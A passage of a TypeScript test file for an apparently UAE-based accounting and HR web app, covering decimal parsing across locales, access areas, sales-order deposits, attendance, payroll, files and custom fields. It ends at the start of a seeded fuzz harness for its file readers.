	assert.equal(decode(new TextEncoder().encode('Café'), 'windows-1252'), 'Café', 'UTF-8 stays UTF-8');
	const html = readHtmlTable('<table><tr><th>ID</th><th>Deal name</th></tr><tr><td>1</td><td>A &amp; B<br>phase 2</td></tr><tr><td></td><td></td></tr></table>');
	assert.deepEqual(html.headers, ['ID', 'Deal name']);
	assert.deepEqual(html.rows.map((r) => r.cells), [['1', 'A & B\nphase 2']]);
	assert.equal(currencyCode('US Dollar'), 'USD');
	assert.equal(currencyCode('UAE Dirham'), 'AED');
	assert.equal(currencyCode('eur'), 'EUR');
	for (const yes of ['true', 'Completed', 'Done', 'Y', 'Выполнено']) assert.ok(truthy(yes), yes);
	for (const no of ['false', 'Not started', 'To do', 'Open', '']) assert.ok(!truthy(no), no);
	// A HubSpot association list links to its first record; an unmapped column stays out of the row.
	const f = crmFile('hubspot', 'deals.csv', parseCsv('Deal Name,Associated Company IDs,Colour\nX,"11;12",red\n'));
	assert.deepEqual(toBundle([f], 'YMD').deals, [{ title: 'X', account: '11' }]);
	// The day a deal was won and the day it was expected to are two; with one of them, it is the date of both columns' meaning.
	const won = crmFile('pipedrive', 'deals-1.csv', parseCsv('Deal - ID,Deal - Title,Deal - Status,Deal - Expected close date,Deal - Won time\n1,X,Won,2026-04-15,2026-03-29 10:00:00\n2,Y,Won,,2026-03-29 10:00:00\n'));
	assert.deepEqual(toBundle([won], 'YMD').deals.map((d) => [d.close_date, d.closed_date]), [['2026-04-15', '2026-03-29'], ['2026-03-29', '2026-03-29']]);
});

test('CRM import strings: every app, kind, field and activity has its words', () => {
	const keys: Record<string, string> = en;
	for (const s of CRM_SOURCES) assert.ok(keys[`crmi.where.${s}`], `crmi.where.${s}`);
	for (const s of Object.keys(API_SOURCES)) assert.ok(keys[`crmi.api.${s}`], `crmi.api.${s}`);
	for (const k of [...FILE_KINDS, 'skip']) assert.ok(keys[`crmi.kind.${k}`], `crmi.kind.${k}`);
	for (const f of new Set(Object.values(FIELDS).flat())) assert.ok(keys[`crmi.f.${f}`], `crmi.f.${f}`);
	for (const a of ['note', 'call', 'meeting', 'email', 'task']) assert.ok(keys[`crmi.act.${a}`], `crmi.act.${a}`);
});

test('decimal input: thousands and decimals are read however they are written, and nothing is guessed', () => {
	const read: Record<string, string> = {
		'100.00': '100.00', '1.500': '1.500', ' 007.5 ': '007.5', '-60.00': '-60.00',
		'2,000.00': '2000.00', '1,234,567.5': '1234567.5', '1.500,50': '1500.50', '1.500,500': '1500.500',
		'10,5': '10.5', '1500,50': '1500.50', '100,00': '100.00', '0,500': '0.500', '-10,5': '-10.5', '10,1234': '10.1234',
		'1 500,50': '1500.50', '1\u00a0500': '1500', '1\u202f234\u202f567.89': '1234567.89',
		'1,234,567': '1234567', '12,34,567': '1234567', '1,23,456.50': '123456.50', '1.234.567': '1234567',
		'١٬٠٠٠٫٥٠': '1000.50', '١٬٥٠٠': '1500', '۱۲٫۵': '12.5'
	};
	for (const [typed, value] of Object.entries(read)) assert.equal(decimalInput(typed), value, typed);
	// No number: left as typed, so the field refuses it.
	for (const bad of ['', '1 5', '1500,500', '1 500,500', '0,500.00', '10,', '1,2,34', '1.500,50.2', '12 34 567,00,1', '1,500.', 'AED 5', '1e3', '--5'])
		assert.ok(!/^-?\d+(\.\d+)?$/.test(decimalInput(bad)), bad);
	try {
		for (const [locale, value] of [['en', '1500'], ['ar', '1500'], ['zh', '1500'], ['hi', '1500'], ['ru', '1,500'], ['es', '1,500']] as const) {
			i18n.locale = locale;
			assert.equal(decimalInput('1,500'), value, locale);
			assert.equal(unclearAmount('-1,500'), value === '1,500');
			assert.equal(normDecimal('AED 1,500'), value === '1,500' ? null : '1500.00');
			for (const clear of ['1500,50', '1 500', '0,500', '1,234,567', '1,500.50']) assert.ok(!unclearAmount(clear), clear);
		}
		assert.equal(decimalInput('1500,50'), '1500.50');
	} finally {
		i18n.locale = 'en';
	}
	assert.equal(sumAmounts(['2,000.00', '-60.00']), '1940.00', 'cash count difference');
});

test('decimal input: what the app prints in any language is read back as the same number, or refused', () => {
	const values = ['0.5', '0.125', '1.5', '1.234', '3.6725', '9.999', '15', '999.999', '1000', '1500.125', '1500.1234', '15000', '15000.125', '60000', '99999', '100000.5', '1234567', '1234567.891', '1234567.8912', '9999999.99'];
	const refused: string[] = [];
	let read = 0;
	try {
		for (const locale of ['en', 'ar', 'ru', 'zh', 'hi', 'es'] as const) {
			i18n.locale = locale;
			for (const v of values.flatMap((x) => [x, `-${x}`])) {
				const number = decimalInput(asTyped(num(v)));
				if (!/^-?\d+(\.\d+)?$/.test(number)) refused.push(`${locale} ${num(v)}`);
				else assert.equal(Number(number), Number(v), `${locale} ${num(v)}`), read++;
				for (const [printed, was] of [[num(v), Number(v)], [money(v), Number(Number(v).toFixed(2))], [money(v, 'USD', 4), Number(v)]] as const) {
					const amount = normDecimal(printed.replace(/[\u200e\u200f]/g, ''));
					if (amount !== null) assert.ok(Math.abs(Number(amount) - was) < 0.0101, `${locale} ${printed} as ${amount}`), read++;
				}
			}
			assert.equal(decimalInput(asTyped('15.000')), locale === 'ru' || locale === 'es' ? asTyped('15.000') : '15.000');
			assert.equal(normDecimal('15.000'), locale === 'ru' || locale === 'es' ? null : '15.00');
			// The app put it there and nobody changed it; or it means one thing only.
			for (const clear of ['15.000', '-1.500']) assert.deepEqual([decimalInput(clear), unclearAmount(clear)], [clear, false]);
			for (const clear of ['0.500', '15.0', '1500.000', '15.0000', '1.234.567', '15.000,00']) assert.ok(!unclearAmount(asTyped(clear)), clear);
		}
		assert.ok(refused.includes('es 60.000') && refused.includes('es 1,234') && refused.includes('ru 1,234') && read > 700, String(read));
		assert.ok(!refused.some((r) => /^(en|zh|hi)/.test(r)), 'a point is the decimal point there');
		// Each spelling the message proposes means only that.
		for (const [typed, whole, part] of [['15.000', '15000', '15.0'], ['1.500', '1500', '1.5'], ['-1,250', '-1250', '-1.25'], ['3.673', '3673', '3.6730']] as const) {
			const says = amountReadings(asTyped(typed));
			assert.deepEqual([says.typed, decimalInput(asTyped(says.whole)), decimalInput(asTyped(says.part))], [typed, whole, part]);
		}
		assert.deepEqual(amountReadings('15.000'), { typed: '15.000', whole: '15000', part: '15,0' });
		// Changed after it was refused: read again, nothing of the refusal left.
		assert.equal(decimalInput(asTyped('15.000').slice(0, -1)), '15.00');
		assert.equal(isDecimal(decimalInput(asTyped('15.000')), 4), false);
	} finally {
		i18n.locale = 'en';
	}
});

test('annual budget spreads formatted totals exactly and rejects invalid input', () => {
	assert.deepEqual(spreadAnnual('12,000.00'), Array(12).fill('1000.00'));
	assert.deepEqual(spreadAnnual('١٢٬٠٠٠٫٠١'), [...Array(11).fill('1000.00'), '1000.01']);
	assert.deepEqual(spreadAnnual('-0.01'), [...Array(11).fill('0.00'), '-0.01']);
	assert.deepEqual(spreadAnnual('0'), Array(12).fill('0.00'));
	for (const bad of ['', 'twelve', '1.333', '1e3', '12,000,000,000,000.01']) assert.equal(spreadAnnual(bad), null);
});

import { AREAS, areaOf, areasOf, choices, seesAll, type Area, type Level } from './access.ts';

const levels0 = (set: Partial<Record<Area, Level>>) => (a: Area): Level => set[a] ?? 'full';
test('access per area: pages map to the server areas; only levels up to the role (and payroll totals) are offered', () => {
	const c = '/c/0190a1b2-0000-7000-8000-000000000001';
	assert.equal(areaOf(c), 'reports', 'the dashboard');
	assert.equal(areaOf(`${c}/invoices/new`), 'sales');
	assert.equal(areaOf(`${c}/purchase-orders/x`), 'purchases');
	assert.equal(areaOf(`${c}/reports/vat`), 'tax');
	assert.equal(areaOf(`${c}/reports/x`), 'reports');
	assert.equal(areaOf(`${c}/justify`), 'bank');
	assert.equal(areaOf(`${c}/settings`), null, 'own security stays reachable');
	assert.equal(areaOf(`${c}/trash`), null);
	assert.equal(areaOf(`${c}/constructor`), null, 'no prototype keys');
	assert.equal(areaOf('/onboarding'), null);
	// The dashboard and projects show sales and purchases too, as on the server.
	assert.deepEqual(areasOf(c), ['reports', 'sales', 'purchases']);
	assert.deepEqual(areasOf(`${c}/projects/x`), ['projects', 'sales', 'purchases']);
	assert.deepEqual(areasOf(`${c}/projects`), ['projects'], 'time tracking needs projects only');
	assert.deepEqual(areasOf(`${c}/reports/vat`), ['tax']);
	assert.deepEqual(areasOf(`${c}/reports/cash`), ['tax', 'purchases']);
	assert.deepEqual(areasOf(`${c}/reports/retention`), ['sales']);
	assert.deepEqual(areasOf(`${c}/reports/forecast`), ['accounting']);
	assert.deepEqual(areasOf(`${c}/reports/subscriptions`), ['sales']);
	assert.deepEqual(areasOf(`${c}/suppliers/x`), ['purchases']);
	assert.deepEqual(areasOf(`${c}/supplier-payments/x`), ['purchases', 'bank'], 'batches pay from a bank account');
	assert.deepEqual(areasOf(`${c}/settings`), []);
	assert.deepEqual(choices('sales', 'full'), ['full', 'view', 'none']);
	assert.deepEqual(choices('sales', 'view'), ['view', 'none']);
	assert.deepEqual(choices('sales', 'none'), ['none']);
	assert.deepEqual(choices('payroll', 'full'), ['full', 'view', 'none'], 'an admin has no totals level');
	assert.deepEqual(choices('payroll', 'none'), ['totals', 'none'], 'the one grant: payroll totals');
	assert.equal(AREAS.length, 17);
	assert.equal(areaOf(`${c}/time`), null, 'everyone keeps their own clock');
	assert.equal(seesAll(levels0({ payroll: 'none', attendance: 'none' }), false), true, 'closed by an accountant role');
	assert.equal(seesAll(levels0({ attendance: 'none' }), true), false, 'an admin without attendance');
	assert.deepEqual([areaOf(`${c}/people`), areaOf(`${c}/recruitment`), areaOf(`${c}/profile`)], ['people', 'people', null], 'self-service is every member\'s');
	assert.equal(areaOf(`${c}/files`), 'files', 'the document store is its own area');
	// Every area has a label in the access editor.
	for (const a of AREAS) assert.ok(`acc.area.${a}` in en, a);
	// Whole-company copies: payroll closed by an accountant's role is no restriction, an admin's is.
	const levels = (set: Partial<Record<Area, Level>>) => (a: Area): Level => set[a] ?? 'full';
	assert.equal(seesAll(levels({ payroll: 'none', people: 'none', team: 'view' }), false), true, 'an unrestricted accountant');
	assert.equal(seesAll(levels({ people: 'none' }), true), false, 'an admin without people');
	assert.equal(seesAll(levels({ payroll: 'totals' }), false), true);
	assert.equal(seesAll(levels({ payroll: 'none' }), true), false, 'an admin without payroll');
	assert.equal(seesAll(levels({ payroll: 'none', sales: 'none' }), false), false);
	assert.equal(seesAll(levels({ settings: 'view' }), true), true, 'a view of settings is enough to read');
});

import { deadlineState, depositLines, progressError, progressStep } from './orders.ts';

test('Progress certificates leave untouched quantities alone and preview the rounded increment', () => {
	const terms = line({ quantity: '3', unit_price: '100000', discount_percent: undefined });
	const prior = { ordered: '3', invoiced: '2', drafted: '0' };
	assert.equal(progressStep(prior, terms, undefined), null);
	assert.equal(progressStep(prior, terms, ''), null);
	assert.equal(progressStep(prior, terms, '66.6667'), null);
	const why = (typed?: string) => progressError(200 / 3, typed); // two of three billed
	assert.deepEqual([why(), why(' '), why('66.6667'), why('8O'), why('60')], [null, null, null, 'invalid_decimal', 'out_of_range'], 'a percentage typed is never left out unsaid');
	assert.deepEqual(progressStep(prior, terms, '٧٥'), { percent: '75', cents: 2500000n });
	assert.deepEqual(progressStep({ ...prior, ordered: '1', invoiced: '0' }, { ...terms, unit_price: '1000000' }, '33.3333'), { percent: '33.3333', cents: 33330000n });
	// Two units at 10.005: 10.01, then 10.00 of the 20.01.
	const fine = line({ quantity: '2', unit_price: '10.005', discount_percent: undefined });
	assert.equal(progressStep({ ordered: '2', invoiced: '0', drafted: '0' }, fine, '50')!.cents, 1001n);
	assert.equal(progressStep({ ordered: '2', invoiced: '1', drafted: '0' }, fine, '100')!.cents, 1000n);
});
import { toInvoiceNotice } from './notices.ts';

test('sales orders: deposit lines per VAT category, the deadline of delivered goods, the bell notice, page areas', () => {
	const breakdown = [
		{ category: 'S' as const, rate: '5', taxable: '8000.00', tax: '400.00' },
		{ category: 'Z' as const, rate: '0', taxable: '2000.00', tax: '0.00' }
	];
	// 30% of each category's net; an amount spread by net with the last part taking the rounding.
	assert.deepEqual(depositLines(breakdown, { percent: '30' }).map((l) => [l.tax_category, l.unit_price]), [['S', '2400.00'], ['Z', '600.00']]);
	assert.deepEqual(depositLines(breakdown, { amount: '1000.01' }).map((l) => l.unit_price), ['800.01', '200.00']);
	assert.equal(computeTotals(depositLines(breakdown, { percent: '30' })).tax_inclusive, '3120.00');
	assert.deepEqual(depositLines(breakdown, {}), []);
	assert.equal(deadlineState(null, false, '2026-12-12'), null);
	assert.equal(deadlineState('2026-12-14', false, '2026-12-12'), 'soon');
	assert.equal(deadlineState('2026-12-30', false, '2026-12-12'), null);
	assert.equal(deadlineState('2026-12-11', false, '2026-12-12'), 'late');
	assert.equal(toInvoiceNotice({ count: 0, overdue: 0 }, '2026-12-12', '/x', 'Go'), null);
	assert.deepEqual(toInvoiceNotice({ count: 3, overdue: 0 }, '2026-12-12', '/x', 'Go'), {
		code: 'to_invoice', date: '2026-12-12', n: 3, href: '/x', cta: 'Go', key: 'to_invoice:2026-12-12:false', tone: 'warn'
	});
	assert.equal(toInvoiceNotice({ count: 3, overdue: 2 }, '2026-12-12', '/x', 'Go')!.tone, 'danger');
	assert.equal(toInvoiceNotice({ count: 3, overdue: 2 }, '2026-12-12', '/x', 'Go')!.n, 2);
	const c = '/c/0190a1b2-0000-7000-8000-000000000001';
	assert.deepEqual(areasOf(`${c}/orders/x`), ['sales']);
	assert.deepEqual(areasOf(`${c}/deliveries`), ['sales', 'inventory'], 'delivery notes move stock');
	assert.deepEqual(areasOf(`${c}/deliveries/x`), ['sales', 'inventory']);
});

test('sales orders: fixed deposits never allocate a negative category after rounding', () => {
	const breakdown = (['S', 'Z', 'E', 'O'] as const).map((category) => ({
		category, rate: category === 'S' ? '5' : category === 'Z' ? '0' : null, taxable: '1.00', tax: '0.00'
	}));
	for (const amount of ['0.01', '0.02', '0.03', '0.05', '1.02', '3.99', '4.00']) {
		const lines = depositLines(breakdown, { amount });
		assert.ok(lines.every((l) => !l.unit_price.startsWith('-')), `${amount}: no category can consume more than the remaining deposit`);
		assert.equal(sumAmounts(lines.map((l) => l.unit_price)), amount, 'the requested net amount is preserved');
		assert.equal(computeTotals(lines).tax_exclusive, amount);
	}
	assert.deepEqual(depositLines(breakdown, { amount: '0.02' }).map((l) => l.unit_price), ['0.01', '0.01', '0.00', '0.00']);
	// The same rounding happens on a large advance when the last category has a very small share.
	const uneven = breakdown.map((b, i) => ({ ...b, taxable: i === 3 ? '0.01' : '1000.00' }));
	const lines = depositLines(uneven, { amount: '1000.01' });
	assert.deepEqual(lines.map((l) => l.unit_price), ['333.34', '333.34', '333.33', '0.00']);
	assert.equal(sumAmounts(lines.map((l) => l.unit_price)), '1000.01');
});

test('sales orders: percentages that make up the whole never preview more than the order leaves', () => {
	const s = (taxable: string) => ({ category: 'S' as const, rate: '5', taxable, tax: '0.00' });
	const half = (room?: string, parts = [s('100.19')]) => depositLines(parts, { percent: '50' }, room);
	// 50% of 100.19 is 50.095, so 50.10 + 2.51; the second half finds 50.09, with 2.50 of VAT.
	assert.deepEqual([half('100.19')[0]!.unit_price, computeTotals(half('100.19')).tax_inclusive], ['50.10', '52.61']);
	assert.deepEqual([half('50.09')[0]!.unit_price, computeTotals(half('50.09')).tax_inclusive], ['50.09', '52.59']);
	assert.deepEqual(half('100.00', [s('100.01'), { category: 'Z' as const, rate: '0', taxable: '100.01', tax: '0.00' }]).map((l) => l.unit_price), ['50.01', '49.99'], 'the last category takes what is left');
	assert.equal(half('30.00')[0]!.unit_price, '50.10', 'more than a rounding over: the server refuses it as asked');
	assert.equal(half()[0]!.unit_price, '50.10');
});

test('attendance clock: one tap per state, the running total, typed punches in UAE time', () => {
	assert.deepEqual(nextActions('out'), { main: 'in' });
	assert.deepEqual(nextActions('in'), { main: 'out', other: 'break_start' });
	assert.deepEqual(nextActions('break'), { main: 'break_end' });
	const p = (kind: Punch['kind'], at: string): Punch => ({ kind, at, source: 'app' });
	const day = [p('in', '2026-12-01T08:00:00+04:00'), p('break_start', '2026-12-01T12:00:00+04:00'), p('break_end', '2026-12-01T13:00:00+04:00')];
	assert.equal(workedSoFar(day, Date.parse('2026-12-01T15:30:00+04:00')), 6 * 60 + 30, 'four hours, the break, then 2:30 running');
	assert.equal(workedSoFar(day.slice(0, 2), Date.parse('2026-12-01T15:30:00+04:00')), 4 * 60, 'on a break the total stops');
	assert.deepEqual(punchesFrom('2026-12-01', { in: '22:00', breaks: [], out: '06:00' }), [
		{ kind: 'in', at: '2026-12-01T22:00:00+04:00' },
		{ kind: 'out', at: '2026-12-02T06:00:00+04:00' }
	], 'a night shift ends the next day');
	assert.deepEqual(punchesFrom('2026-12-01', { in: '08:00', breaks: [], out: '' }).map((x) => x.kind), ['in'], 'empty times are left out');
	assert.equal(uaeTime('2026-12-01T04:05:00Z'), '08:05', 'UAE time whatever the browser zone');
	assert.deepEqual(timesOf(day), { in: '08:00', breaks: [{ start: '12:00', end: '13:00' }], out: '' });
	const split = [p('in', '2026-12-01T08:00:00+04:00'), p('break_start', '2026-12-01T10:00:00+04:00'),
		p('break_end', '2026-12-01T10:30:00+04:00'), p('break_start', '2026-12-01T14:00:00+04:00'),
		p('break_end', '2026-12-01T14:30:00+04:00'), p('out', '2026-12-01T17:00:00+04:00')];
	const edited = punchesFrom('2026-12-01', { ...timesOf(split), out: '17:05' });
	assert.deepEqual(edited.slice(0, -1), split.slice(0, -1).map(({ kind, at }) => ({ kind, at })));
	assert.equal(workedSoFar(edited.map((p) => ({ ...p, source: 'manager' })), 0), 485);
	const open = [p('in', '2026-12-01T22:00:21+04:00'), p('break_start', '2026-12-02T00:30:31+04:00')];
	assert.deepEqual(punchesFrom('2026-12-01', timesOf(open), open), open.map(({ kind, at }) => ({ kind, at })));
	assert.equal(shiftMonth('2026-12', 1), '2027-01');
	assert.equal(shiftMonth('2026-01', -1), '2025-12');
});

import { byStage, expiryTone, reminderDays, stageId, withoutIloe, type Applicant } from './people.ts';

test('people: document urgency, reminder days, stage ids and the pipeline columns', () => {
	assert.deepEqual([expiryTone(-1), expiryTone(0), expiryTone(60), expiryTone(61), expiryTone(null)], ['danger', 'warn', 'warn', 'ok', '']);
	assert.equal(expiryTone(45, 30), 'ok', 'the first reminder stage is the company\'s');
	assert.deepEqual(reminderDays('7, 60,30 ; 30'), [60, 30, 7]);
	assert.deepEqual(reminderDays(''), []);
	assert.equal(stageId('Technical interview', ['new']), 'technical_interview');
	assert.equal(stageId('New', ['new']), 'new_2');
	assert.equal(stageId('مقابلة', []), 'stage', 'a name without Latin letters still gets a valid id');
	const a = (id: string, stage: string, status: Applicant['status'] = 'active') => ({ id, stage, status }) as Applicant;
	const cols = byStage([a('1', 'new'), a('2', 'offer'), a('3', 'gone'), a('4', 'new', 'hired')], [{ id: 'new', name: 'New' }, { id: 'offer', name: 'Offer' }]);
	assert.deepEqual([...cols.entries()].map(([k, v]) => [k, v.map((x) => x.id)]), [['new', ['1', '3']], ['offer', ['2']]]);
	// Unemployment insurance: current employees without a current policy (an upload waiting for HR is not one yet).
	const staff = [{ id: 'a' }, { id: 'b' }, { id: 'c', end_date: '2026-01-31' }, { id: 'd' }];
	const docs = [
		{ employee_id: 'a', kind: 'iloe', status: 'current' },
		{ employee_id: 'b', kind: 'iloe', status: 'pending' },
		{ employee_id: 'd', kind: 'passport', status: 'current' }
	];
	assert.deepEqual(withoutIloe(staff, docs, '2026-12-14').map((p) => p.id), ['b', 'd']);
});

import { blankPay, payBody } from './people.ts';
import { fixedDeductions, needsPay, payFirstDay, typedDeductions, type Employee } from './payroll.ts';

test('a new employee\'s pay terms and who a pay run would refuse', () => {
	const pay = { ...blankPay(), basic: '12,500.50', housing: '٣٠٠٠', iban: ' AE07 0331 ' };
	assert.deepEqual(payBody(pay), { pay: { basic: '12500.50', housing: '3000', transport: '', other_allowances: '', routing_code: '', iban: 'AE07 0331', hours_per_week: null } });
	assert.deepEqual(payBody({ ...pay, mode: 'off' }), { off_payroll: true }, 'not on payroll sends no pay');
	assert.deepEqual(payBody({ ...pay, mode: 'later' }), {}, 'later: neither');
	const e = (id: string, joining_date: string, more: Partial<Employee> = {}) => ({ id, name: id, joining_date, payroll_ready: false, ...more }) as Employee;
	const list = [e('ready', '2026-01-01', { payroll_ready: true }), e('joiner', '2026-11-30'), e('later', '2026-12-01'), e('gone', '2026-01-01', { end_date: '2026-10-31' }), e('partner', '2026-01-01', { off_payroll: true }), e('leaver', '2026-01-01', { end_date: '2026-11-01' })];
	assert.deepEqual(needsPay(list, '2026-11').map((x) => x.id), ['joiner', 'leaver']);
	assert.equal(payFirstDay(e('raised', '2026-01-01', { basic: '10000', next_pay_from: '2027-01-01' }), { basic: '12000', housing: '', transport: '', other_allowances: '' }), '2027-01-01', 'after December was approved');
});

import { folderOption, folderRetention, linkState as fileLinkState, LINK_AREAS, LINK_KINDS, parseTags, previewRequests, recordHref, retentionPresets, seesLink, signedBy, tagsOf, trail as folderTrail, tree as folderTree, uploadProblem, type FileItem, type Folder } from './files.ts';

test('document previews discard late fetches even after reopening the same scan', () => {
	const start = previewRequests();
	const first = start('A');
	const second = start('B');
	assert.equal(first('B'), false);
	assert.equal(second('B'), true);
	const reopened = start('A');
	assert.equal(first('A'), false);
	assert.equal(second('B'), false);
	assert.equal(reopened(undefined), false);
	assert.equal(reopened('A'), true);
});

test('files: uploads, tags, the folder tree and link states', () => {
	assert.equal(uploadProblem('Lease.PDF', 1000), null);
	assert.equal(uploadProblem('run.exe', 1000), 'file_type');
	assert.equal(uploadProblem('noext', 1000), 'file_type');
	assert.equal(uploadProblem('big.pdf', 5 * 1024 * 1024 + 1), 'file_too_large');
	assert.deepEqual(parseTags(' VAT, vat ,2026,, Lease'), ['VAT', '2026', 'Lease']);
	const file = (tags: string[]) => ({ tags }) as FileItem;
	assert.deepEqual(tagsOf([file(['b', 'a']), file(['a'])]), ['a', 'b'], 'most used first');
	const f = (id: string, parent: string | null) => ({ id, parent_id: parent, name: id }) as Folder;
	const all = [f('finance', null), f('2026', 'finance'), f('hr', null), f('loop', 'loop2'), f('loop2', 'loop')];
	assert.deepEqual(folderTree(all).map((x) => `${x.depth}:${x.id}`), ['0:finance', '1:2026', '0:hr']);
	const root = f('Tax archive', null);
	const managed = { ...root, id: 'archive', managed_archive: true };
	assert.deepEqual(folderTree([root, managed]).map((x) => folderOption(x, 'Managed')), [
		{ value: root.id, label: 'Tax archive' },
		{ value: managed.id, label: 'Tax archive (Managed)' }
	]);
	// The tax archive keeps at least seven years: its folders neither offer nor resubmit the five set before.
	const archive = { parent_id: null, managed_archive: true, retention_years: 5 };
	assert.deepEqual(retentionPresets(archive), ['7', '10', '15']);
	assert.equal(folderRetention(archive), '7');
	assert.equal(folderRetention({ ...archive, retention_years: 15 }), '15');
	const period = { parent_id: 'archive', managed_archive: true, retention_years: null };
	assert.deepEqual([retentionPresets(period), folderRetention(period)], [['', '7', '10', '15'], ''], 'the archive’s own');
	const ordinary = { parent_id: null, managed_archive: false, retention_years: 5 };
	assert.deepEqual([retentionPresets(ordinary), folderRetention(ordinary)], [['', '5', '7', '10', '15'], '5']);
	assert.deepEqual([retentionPresets(null), folderRetention(null)], [['', '5', '7', '10', '15'], '']);
	assert.deepEqual(folderTrail(all, '2026').map((x) => x.id), ['finance', '2026']);
	assert.equal(folderTrail(all, 'loop').length, 12, 'a cycle stops at the depth limit');
	assert.equal(fileLinkState({ revoked: false, expired: true, status: 'open', kind: 'share' }), 'expired');
	assert.equal(fileLinkState({ revoked: false, expired: true, status: 'signed', kind: 'signature' }), 'signed', 'a signed link stays signed');
	assert.equal(fileLinkState({ revoked: true, expired: false, status: 'open', kind: 'request' }), 'revoked');
	assert.equal(recordHref('c1', { kind: 'invoice', id: 'i1' }), '/c/c1/invoices/i1');
	assert.equal(recordHref('c1', { kind: 'delivery_note', id: 'd1' }), '/c/c1/deliveries/d1');
	assert.equal(recordHref('c1', { kind: 'contract', id: 'k1' }), '/c/c1/crm?tab=contracts&contract=k1');
	assert.deepEqual(Object.keys(LINK_AREAS).sort(), [...LINK_KINDS].sort(), 'every link kind has its areas');
	const lv = (closed: Area[]) => (a: Area) => (closed.includes(a) ? 'none' : 'full');
	assert.equal(seesLink('employee', lv([]), false), false, 'an accountant never sees employee files');
	assert.equal(seesLink('employee', lv([]), true) && !seesLink('employee', lv(['people']), true), true, 'People decides for an admin');
	assert.equal(seesLink('delivery_note', lv(['inventory']), false), false, 'a delivery note shows stock locations');
	assert.equal(seesLink('invoice', lv(['files']), true), false, 'no Files, no linked files');
	assert.equal(seesLink('supplier', lv([]), false), true);
});

test('signed versions: the typed name and time, or the UAE PASS signer and time', () => {
	const typed = { signer: 'Khalid', email: null, typed_name: 'Khalid Nasser', accepted_at: '2026-12-01T10:00:00Z', ip: null, user_agent: null, sha256: 'ab' };
	assert.deepEqual(signedBy(typed), { name: 'Khalid Nasser', at: '2026-12-01T10:00:00Z' });
	const uae = { method: 'uaepass' as const, environment: 'staging' as const, signer: 'Khalid', signed_at: '2026-12-02T09:00:00Z', sha256: 'ab', signed_sha256: 'cd' };
	assert.deepEqual(signedBy(uae), { name: 'Khalid', at: '2026-12-02T09:00:00Z' });
	assert.equal(signedBy({ ...uae, signer: null }).name, '—');
	const certified = { ...uae, certificate_name: 'KHALID NASSER', timestamp: '2026-12-02T08:59:58Z' };
	assert.deepEqual(signedBy(certified), { name: 'KHALID NASSER', at: '2026-12-02T08:59:58Z' }, 'what UAE PASS certified first');
});

test('custom fields: list filters, import columns, display and pruning', () => {
	const f = (key: string, type: FieldDef['type'], extra: Partial<FieldDef> = {}): FieldDef => ({
		key, record: 'customer', label: key, type, options: [], required: false, print: false, list: true, ...extra
	});
	const defs = [f('tier', 'choice', { options: ['Gold', 'Silver'], label: 'Tier', label_ar: 'الفئة' }), f('vip', 'yes_no'), f('tags', 'multi_choice', { options: ['VIP', 'Export'] })];
	assert.equal(passes({ tier: 'Gold', vip: true, tags: ['VIP'] }, { tier: 'Gold', vip: 'yes', tags: 'VIP' }, defs), true);
	assert.equal(passes({ tier: 'Gold' }, { vip: 'no' }, defs), true, 'unset yes/no is no');
	assert.equal(passes({ tier: 'Silver' }, { tier: 'Gold' }, defs), false);
	assert.equal(passes(undefined, { tier: '' }, defs), true);
	// A choice may be called yes or no: the type of the field says which it is.
	const asked = [f('gift', 'choice', { options: ['yes', 'no'] }), f('marks', 'multi_choice', { options: ['yes', 'no'] })];
	const sales = [{ gift: 'yes', marks: ['no'], total: 100 }, { gift: 'no', marks: ['yes'], total: 200 }];
	const total = (filter: Record<string, string>) => sales.filter((x) => passes(x, filter, asked)).reduce((s, x) => s + x.total, 0);
	assert.deepEqual([total({ gift: 'yes' }), total({ gift: 'no' }), total({ marks: 'yes' }), total({ marks: 'no' })], [100, 200, 200, 100]);
	assert.equal(passes({}, { tier: 'Gold' }, []), true, 'a filter of a field the list does not show filters nothing');
	assert.deepEqual(customColumns(['Name', 'cf_vip', ' tier ', 'الفئة'], defs, 'customer'), [{ index: 2, key: 'tier', type: 'choice' }, { index: 1, key: 'vip', type: 'yes_no' }]);
	assert.deepEqual(customColumns(['cf_tier'], defs, 'item'), [], 'other record types');
	assert.equal(display(defs[1]!, true, (b) => (b ? 'Yes' : 'No')), 'Yes');
	assert.equal(display(defs[2]!, ['VIP', 'Export'], () => ''), 'VIP, Export');
	assert.deepEqual(pruneValues(defs, 'customer', { tier: 'Gold', gone: 1, vip: '', tags: [] }), { tier: 'Gold' });
	// Every rule object has its events, condition fields and record type; field-less ones offer no field events.
	for (const o of OBJECTS) {
		assert.ok(EVENTS[o].length && RULE_FIELDS[o].length && o in RECORD_OF, o);
		if (RECORD_OF[o] === null) assert.ok(!EVENTS[o].includes('field_changed'), `${o} has no custom fields`);
		else assert.ok(RECORDS.includes(RECORD_OF[o]!), o);
	}
	assert.deepEqual(DAYS.invoice_due, [0, 14], 'up to the 14 days of Decree-Law Art. 67(1)');
});

// --- Security: fuzzing the readers of files users pick, and URL sinks (every test name starts with fuzz_) ---
// Seeded xorshift32, so a failure replays; SECURITY_ITERATIONS=n raises every loop to at least n rounds.
// Every target: no exception but the reader's own clean errors, no call slower than SLOW ms (a frozen tab),
// output bounded by the input.
import { elements, excelDate, SETTLEMENT_PRESETS, unzip, xmlText } from './importers.ts';
import { lacking, safeUrl, typedRows } from './validators.ts';

type Rng = (n: number) => number;
const rounds = (n: number) => Math.max(n, Number(process.env.SECURITY_ITERATIONS) || 0);
const SLOW = 2000;

function xorshift(seed: number): Rng {
	let s = seed | 0 || 1;
	return (n) => {
		s ^= s << 13;
		s ^= s >>> 17;
		s ^= s << 5;
		return (s >>> 0) % n;
	};
}

async function timed<T>(what: string, f: () => T | Promise<T>, limit = SLOW): Promise<T> {
	const t0 = performance.now();
	const out = await f();
	const ms = performance.now() - t0;
	assert.ok(ms < limit, `${what}: ${Math.round(ms)} ms`);
	return out;
}

/** The zip and XLSX readers' own errors, or the platform's inflate error (zlib code; Node 26 and browsers also refuse bytes after its end) for a broken deflate stream. */
const CLEAN = ['not a zip file', 'bad zip directory', 'no worksheet', 'zip too large', 'sheet too large'];
const isClean = (e: unknown) => e instanceof Error && (CLEAN.includes(e.message) || /^(Z_|ERR_TRAILING_JUNK)/.test(String((e as { code?: unknown }).code)));
async function settle<T>(what: string, f: () => Promise<T>): Promise<T | null> {
	try {
		return await timed(what, f);
	} catch (e) {
		assert.ok(isClean(e), `${what}: ${e instanceof Error ? e.stack : e}`);
		return null;
	}
}

const TOKENS = ['"', '""', ',', ';', '\t', '\r', '\n', '\r\n', '\uFEFF', '\0', '\uD800', '<', '>', '/>', '</', '&', '&#', '&#99999999;', '&#x110000;', '&#abc;', '&amp;', '&e;',
